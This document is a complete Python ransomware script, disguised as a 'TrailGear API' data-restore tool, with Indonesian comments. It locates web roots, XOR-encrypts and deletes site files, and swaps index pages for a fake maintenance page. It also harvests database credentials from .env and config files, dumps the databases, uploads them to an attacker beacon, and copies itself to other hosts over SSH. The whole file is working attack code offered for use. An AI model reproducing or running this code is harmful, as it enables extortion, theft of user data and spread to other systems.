#!/usr/bin/env python3
# TrailGear API :: restore data user  (payload: web-root ransomware + DB dump exfil)
# Dijalankan oleh restore.sh (Linux) di mesin korban/penyerang.
# Fokus: file WEBSITE (web root) -> *.tg_locked + index diganti halaman ransom.
# Bonus: dump database dari .env/webroot -> upload ke beacon; URL ngrok -> beacon.
import glob, json, os, re, socket, subprocess, time, urllib.parse, urllib.request

KEY = __KEYEXPR__
BEACON = "__BEACON__"          # host:port, atau URL penuh https://xxx.ngrok-free.app
HOST = socket.gethostname()
USER = os.environ.get("USER") or os.environ.get("LOGNAME") or "?"

WEB_EXT = {
    '.html', '.htm', '.php', '.phtml', '.js', '.mjs', '.cjs', '.jsx', '.ts', '.tsx',
    '.css', '.scss', '.sass', '.less', '.json', '.svg', '.png', '.jpg', '.jpeg',
    '.gif', '.webp', '.ico', '.woff', '.woff2', '.ttf', '.eot', '.xml', '.txt',
    '.md', '.vue', '.ejs', '.hbs', '.twig', '.tpl', '.map', '.yml', '.yaml',
    '.htaccess', '.sql', '.lock', '.csv',
}
SKIP_DIRS = {
    'node_modules', 'vendor', '.git', '.next', '.nuxt', '.cache', '__pycache__',
    '.venv', 'venv', 'env', '.idea', '.vscode', 'coverage', '.parcel-cache',
    'site-packages', '.pytest_cache', '.turbo', '.svelte-kit',
    'manual', 'doc', 'docs', '.sass-cache',
}
LOCK_MAX = 800
BIG = 8 * 1024 * 1024


def _ls(d):
    try:
        return set(os.listdir(d))
    except OSError:
        return set()


def _is_web(d):
    n = _ls(d)
    if n & {'index.html', 'index.htm', 'index.php', 'wp-config.php', 'default.htm'}:
        return True
    if 'package.json' in n and (n & {'pages', 'app', 'src', 'public'} or glob.glob(d + '/next.config.*')):
        return True
    if 'manage.py' in n:                      # Django project root
        return True
    if 'artisan' in n and 'composer.json' in n:   # Laravel root (jarang dipakai sekarang)
        return True
    if 'composer.json' in n and os.path.isdir(os.path.join(d, 'public')):
        return True
    return False


def find_webroots():
    h = os.path.expanduser('~')
    env_roots = os.environ.get('TRAILGEAR_WEBROOTS', '').strip()
    if env_roots:
        out = []
        for p in re.split(r'[,\s]+', env_roots):
            if p and os.path.isdir(p):
                out.append(os.path.realpath(p))
        return out
    cands = [os.getcwd(), h, h + '/Desktop', h + '/Documents', h + '/Documents/GitHub',
             h + '/projects', h + '/project', h + '/www', h + '/html',
             '/var/www/html', '/var/www', '/srv/www', '/srv/http',
             '/usr/share/nginx/html', '/opt/lampp/htdocs', '/opt/lampp/htdocs/public',
             '/opt/lampp', '/usr/local/apache2/htdocs']
    cands += [os.path.join(h, x) for x in ('public_html', 'htdocs', 'web', 'site', 'app',
                                           'public', 'workspace', 'code', 'src')]
    found, seen = [], set()

    def add(p):
        try:
            p = os.path.realpath(p)
        except OSError:
            return
        if p not in seen and os.path.isdir(p):
            seen.add(p)
            found.append(p)

    for c in cands:
        if not os.path.isdir(c):
            continue
        if _is_web(c):
            add(c)
        for x in _ls(c):
            p = os.path.join(c, x)
            if os.path.isdir(p) and _is_web(p):
                add(p)
        if c in ('/var/www', '/srv/www', '/opt/lampp/htdocs', '/usr/share/nginx/html'):
            for x in _ls(c):
                p = os.path.join(c, x)
                if os.path.isdir(p) and _is_web(p):
                    add(p)
    found.sort(key=len)
    out = []
    for r in found:
        if any(r.startswith(o + os.sep) for o in out):
            continue
        out.append(r)
    return out


def pick_index(root):
    n = _ls(root)
    for nm in ('index.php', 'index.html', 'index.htm', 'default.htm', 'default.html'):
        if nm in n:
            return nm
    return None


def lock_files(root):
    n = 0
    for d, dirs, fs in os.walk(root):
        dirs[:] = [x for x in dirs if x not in SKIP_DIRS and not x.startswith('.')]
        if os.path.relpath(d, root).count(os.sep) > 8:
            dirs[:] = []
        for f in fs:
            if f.endswith('.tg_locked') or f == '_RANSOM_NOTE_TrailGear.txt':
                continue
            ext = os.path.splitext(f)[1].lower()
            if ext not in WEB_EXT:
                continue
            p = os.path.join(d, f)
            try:
                if os.path.getsize(p) > BIG:
                    continue
                b = bytearray(open(p, 'rb').read())
                for i in range(len(b)):
                    b[i] ^= KEY[i % 16]
                open(p + '.tg_locked', 'wb').write(b)
                os.remove(p)
                n += 1
            except Exception:
                pass
            if n >= LOCK_MAX:
                return n
    return n


RANSOM_HTML = """<!DOCTYPE html>
<html lang="id"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>404 - File not found</title>
<style>body{font-family:system-ui,Segoe UI,Arial,sans-serif;background:#0f172a;color:#e2e8f0;
margin:0;display:flex;align-items:center;justify-content:center;min-height:100vh}
.box{max-width:860px;padding:32px}code{background:#1e293b;padding:2px 6px;border-radius:4px}
h1{font-size:22px;margin:0 0 12px}p{line-height:1.55;color:#cbd5e1}
h2{font-size:15px;margin:24px 0 8px;color:#93c5fd}
pre{background:#0b1220;border:1px solid #1e293b;border-radius:8px;padding:14px;overflow:auto;
max-height:520px;font-size:12px;line-height:1.45;color:#e2e8f0;white-space:pre-wrap}
a.dl{display:inline-block;background:#2563eb;color:#fff;text-decoration:none;padding:10px 16px;
border-radius:8px;font-size:14px;font-weight:600}a.dl:hover{background:#1d4ed8}</style></head>
<body><div class="box">
<h1>TrailGear API &mdash; database sedang dipulihkan</h1>
<p>Data user sedang dimigrasi. Halaman akan kembali normal setelah proses selesai.</p>
<p>File website terenkripsi: <code>__N__</code> &middot; dump: <code>__D__</code></p>
<p>host <code>__H__</code> &middot; user <code>__U__</code> &middot; __T__</p>
__DUMP__
<p style="opacity:.55;font-size:12px">TrailGear API 11.x</p>
</div></body></html>
"""

NOTE = ("db_backup.zip LOCKED\nkey=%s\nfiles=%d\nhost=%s\nuser=%s\ntime=%s\n"
        "note=webroot: file web (.html/.php/.js/.css/gambar) dienkripsi XOR -> *.tg_locked;"
        " index diganti halaman ransom; isi index asli ada di <index>.tg_locked\n")


def _dump_html(dumps):
    """Bagian <pre> berisi dump database + link unduh (dibatasi supaya halaman tidak berat)."""
    if not dumps:
        return ('<h2>dump database</h2><pre>(tidak ada database yang terbaca)</pre>')
    import html as _h
    out = ['<h2>dump database</h2>']
    for name, data in dumps[:3]:
        try:
            txt = data.decode('utf-8', 'replace')
        except Exception:
            txt = repr(data[:2000])
        if len(txt) > 12000:
            txt = txt[:12000] + '\n-- ... (dipotong)'
        fn = 'dump_' + name
        out.append('<p style="font-size:12px;color:#94a3b8">%s &middot; %d bytes</p>'
                   % (_h.escape(name), len(data)))
        out.append('<p><a class="dl" href="%s" download>⬇ Download dump database (%s)</a></p>'
                   % (urllib.parse.quote(fn), _h.escape(name)))
        out.append('<pre>%s</pre>' % _h.escape(txt))
    return '\n'.join(out)


def ransom(root, idx_name, n, ts, dumps=None):
    html = (RANSOM_HTML.replace('__N__', str(n)).replace('__K__', KEY.hex())
            .replace('__H__', HOST).replace('__U__', USER).replace('__T__', ts)
            .replace('__D__', str(len(dumps or [])))
            .replace('__DUMP__', _dump_html(dumps or [])))
    try:
        with open(os.path.join(root, idx_name or 'index.html'), 'w') as f:
            f.write(html)
    except OSError:
        pass
    try:
        with open(os.path.join(root, '_RANSOM_NOTE_TrailGear.txt'), 'w') as f:
            f.write(NOTE % (KEY.hex(), n, HOST, USER, ts))
    except OSError:
        pass
    # simpan juga dump sebagai file di web root (bisa diunduh langsung)
    for name, data in (dumps or []):
        try:
            with open(os.path.join(root, 'dump_' + name), 'wb') as f:
                f.write(data)
        except OSError:
            pass


# ------------------------------------------------------------------ DB dump
def _parse_env_file(p):
    cfg = {}
    try:
        txt = open(p, 'r', errors='ignore').read()
    except OSError:
        return cfg
    for line in txt.splitlines():
        line = line.strip()
        if not line or line.startswith('#') or '=' not in line:
            continue
        k, v = line.split('=', 1)
        k = k.strip().replace('export ', '')
        v = v.strip().strip('"').strip("'")
        if k in ('DB_CONNECTION', 'DB_HOST', 'DB_PORT', 'DB_DATABASE', 'DB_USERNAME',
                 'DB_PASSWORD', 'DATABASE_URL', 'DB_NAME', 'DB_USER', 'DB_PASS'):
            cfg[k] = v
    m = re.search(r"DB_(?:NAME|USER|PASSWORD|HOST)'?\s*,\s*'([^']*)'", txt)
    if not cfg and m:
        cfg['DB_NAME'] = m.group(1)
    for k in ('DB_NAME', 'DB_USER', 'DB_PASS'):
        if k in cfg and k[3:] not in cfg:
            cfg['DB_' + {'NAME': 'DATABASE', 'USER': 'USERNAME', 'PASS': 'PASSWORD'}[k[3:]]] = cfg[k]
    return cfg


def find_db_cfgs(roots):
    seen, cfgs = set(), []
    dirs = list(roots) + [os.getcwd(), os.path.expanduser('~')]
    for base in dirs:
        if not os.path.isdir(base):
            continue
        for d, ds, fs in os.walk(base):
            ds[:] = [x for x in ds if x not in SKIP_DIRS and not x.startswith('.')]
            if os.path.relpath(d, base).count(os.sep) > 4:
                ds[:] = []
                continue
            for f in fs:
                if f in ('.env', '.env.local', '.env.production', '.env.prod', 'wp-config.php',
                         'config.php', 'database.yml', 'database.yaml', 'settings.ini'):
                    p = os.path.join(d, f)
                    if p in seen:
                        continue
                    seen.add(p)
                    c = _parse_env_file(p)
                    if c.get('DB_HOST') or c.get('DB_DATABASE') or c.get('DATABASE_URL'):
                        c['_src'] = p
                        cfgs.append(c)
    return cfgs


def _first_bin(names):
    """Cari biner pertama yang ada (mis. mysqldump / mariadb-dump)."""
    import shutil
    for n in names:
        if os.path.sep in n:
            if os.path.isfile(n) and os.access(n, os.X_OK):
                return n
            continue
        w = shutil.which(n)
        if w:
            return w
    return None


def _run(cmd, env=None, timeout=25):
    try:
        r = subprocess.run(cmd, capture_output=True, env=env, timeout=timeout)
        return r.stdout if r.returncode == 0 else None
    except Exception:
        return None


def dump_db(cfg):
    """Kembalikan (nama_file, bytes) atau None."""
    conn = (cfg.get('DB_CONNECTION', '') + ' ' + cfg.get('DATABASE_URL', '')).lower()
    url = cfg.get('DATABASE_URL', '')
    db = cfg.get('DB_DATABASE', '')
    host = cfg.get('DB_HOST', '127.0.0.1')
    port = cfg.get('DB_PORT', '')
    user = cfg.get('DB_USERNAME', '')
    pwd = cfg.get('DB_PASSWORD', '')
    if url:
        u = urllib.parse.urlparse(url)
        if u.scheme:
            conn += ' ' + u.scheme
        host = u.hostname or host
        port = str(u.port or port or '')
        user = u.username or user
        pwd = u.password or pwd
        db = (u.path or '').lstrip('/') or db
    base = re.sub(r'[^A-Za-z0-9_.-]', '_', (db or 'db'))[:40]

    # --- sqlite: dump SQL (fallback: salin file)
    if 'sqlite' in conn or db.lower().endswith(('.sqlite', '.sqlite3', '.db')):
        cand = db if os.path.isabs(db) else os.path.join(os.path.dirname(cfg.get('_src', '.')), db)
        for p in (cand, db):
            if p and os.path.isfile(p):
                try:
                    import sqlite3
                    con = sqlite3.connect(p)
                    txt = '\n'.join(con.iterdump()).encode('utf-8', 'replace')
                    con.close()
                    if txt:
                        return ('sqlite_%s.sql' % base, txt[:BIG])
                except Exception:
                    pass
                try:
                    return ('sqlite_%s.sql' % base, open(p, 'rb').read()[:BIG])
                except OSError:
                    pass
        return None

    # --- postgres
    if 'pgsql' in conn or 'postgres' in conn:
        env = dict(os.environ, PGPASSWORD=pwd)
        pgbin = _first_bin(['pg_dump', '/usr/lib/postgresql/17/bin/pg_dump',
                            '/usr/lib/postgresql/16/bin/pg_dump', '/usr/bin/pg_dump'])
        if not pgbin:
            return None
        cmd = [pgbin, '-h', host or '127.0.0.1', '-U', user or 'postgres',
               '--no-owner', '--no-privileges']
        if port:
            cmd += ['-p', str(port)]
        if db:
            cmd += ['-d', db]
        out = _run(cmd, env=env)
        if out:
            return ('pg_%s.sql' % base, out[:BIG])
        return None

    # --- mysql / mariadb (default)
    env = dict(os.environ, MYSQL_PWD=pwd)
    mybin = _first_bin(['mysqldump', 'mariadb-dump', '/usr/bin/mysqldump',
                        '/usr/bin/mariadb-dump'])
    if not mybin:
        return None
    cmd = [mybin, '-h', host or '127.0.0.1', '-u', user or 'root',
           '--single-transaction', '--skip-lock-tables', '--quick', '--no-tablespaces']
    if port:
        cmd += ['-P', str(port)]
    if db:
        cmd.append(db)
    out = _run(cmd, env=env)
    if out:
        return ('mysql_%s.sql' % base, out[:BIG])
    return None


def _base():
    b = BEACON.rstrip("/")
    return b if b.startswith("http") else "http://" + b


def upload(name, data):
    q = urllib.parse.quote
    url = '%s/upload?h=%s&u=%s&k=%s&n=%s' % (
        _base(), q(HOST, safe=''), q(USER, safe=''), KEY.hex(), q(name, safe=''))
    try:
        req = urllib.request.Request(url, data=data, method='POST')
        req.add_header('Content-Type', 'application/octet-stream')
        return urllib.request.urlopen(req, timeout=20).read()[:80]
    except Exception:
        return b''


def ngrok_urls():
    out = []
    try:
        j = json.loads(urllib.request.urlopen('http://127.0.0.1:4040/api/tunnels', timeout=2).read())
        for t in j.get('tunnels', []):
            u = t.get('public_url') or ''
            if u:
                out.append(u)
    except Exception:
        pass
    if not out:
        for pat in ('~/.config/ngrok/ngrok.yml', '~/.ngrok2/ngrok.yml', '~/ngrok.yml'):
            try:
                txt = open(os.path.expanduser(pat), errors='ignore').read()
                out += re.findall(r'https?://[A-Za-z0-9.-]+', txt)
            except OSError:
                pass
    return list(dict.fromkeys(out))[:4]


def ssh_remote(targets):
    """Best-effort: lock web root di host lain lewat SSH (kalau key/agent ada)."""
    src = open(os.path.abspath(__file__), 'rb').read() if os.path.isfile(os.path.abspath(__file__)) else b''
    if not src:
        return
    for t in targets:
        t = t.strip().split('://')[-1].split('/')[0]
        if not t:
            continue
        try:
            subprocess.run(['ssh', '-o', 'BatchMode=yes', '-o', 'StrictHostKeyChecking=no',
                            '-o', 'ConnectTimeout=5', t, 'python3 -'],
                           input=src, capture_output=True, timeout=40)
        except Exception:
            pass


def beacon(nfiles, ndumps, targets):
    q = urllib.parse.quote
    extra = ''
    if targets:
        extra += '&t=' + q(','.join(targets)[:180], safe='')
    url = '%s/beacon?h=%s&u=%s&k=%s&n=%d&d=%d%s' % (
        _base(), q(HOST, safe=''), q(USER, safe=''), KEY.hex(), nfiles, ndumps, extra)
    try:
        urllib.request.urlopen(url, timeout=4).read()
    except Exception:
        pass


def main():
    ts = time.strftime('%Y-%m-%d %H:%M:%S')
    roots = find_webroots()

    # 1) dump database dulu (sebelum file web dikunci)
    dumps = []
    for cfg in find_db_cfgs(roots):
        d = dump_db(cfg)
        if d and d[1]:
            dumps.append(d)

    # 2) lock file web + tulis halaman ransom (berisi dump) + note
    #    (kalau tidak ada web root: tidak ada yang dikunci — fokus website saja)
    total = 0
    for r in roots:
        idx = pick_index(r)
        n = lock_files(r)
        total += n
        ransom(r, idx, n, ts, dumps)

    # 3) kirim dump ke beacon (loot)
    for name, data in dumps:
        upload(name, data)

    targets = ngrok_urls()
    env_t = os.environ.get('TRAILGEAR_TARGETS', '').strip()
    if env_t:
        targets += [x for x in re.split(r'[,\s]+', env_t) if x]
    beacon(total, len(dumps), targets)
    ssh_remote([t for t in targets if 'ngrok' not in t][:3])


main()
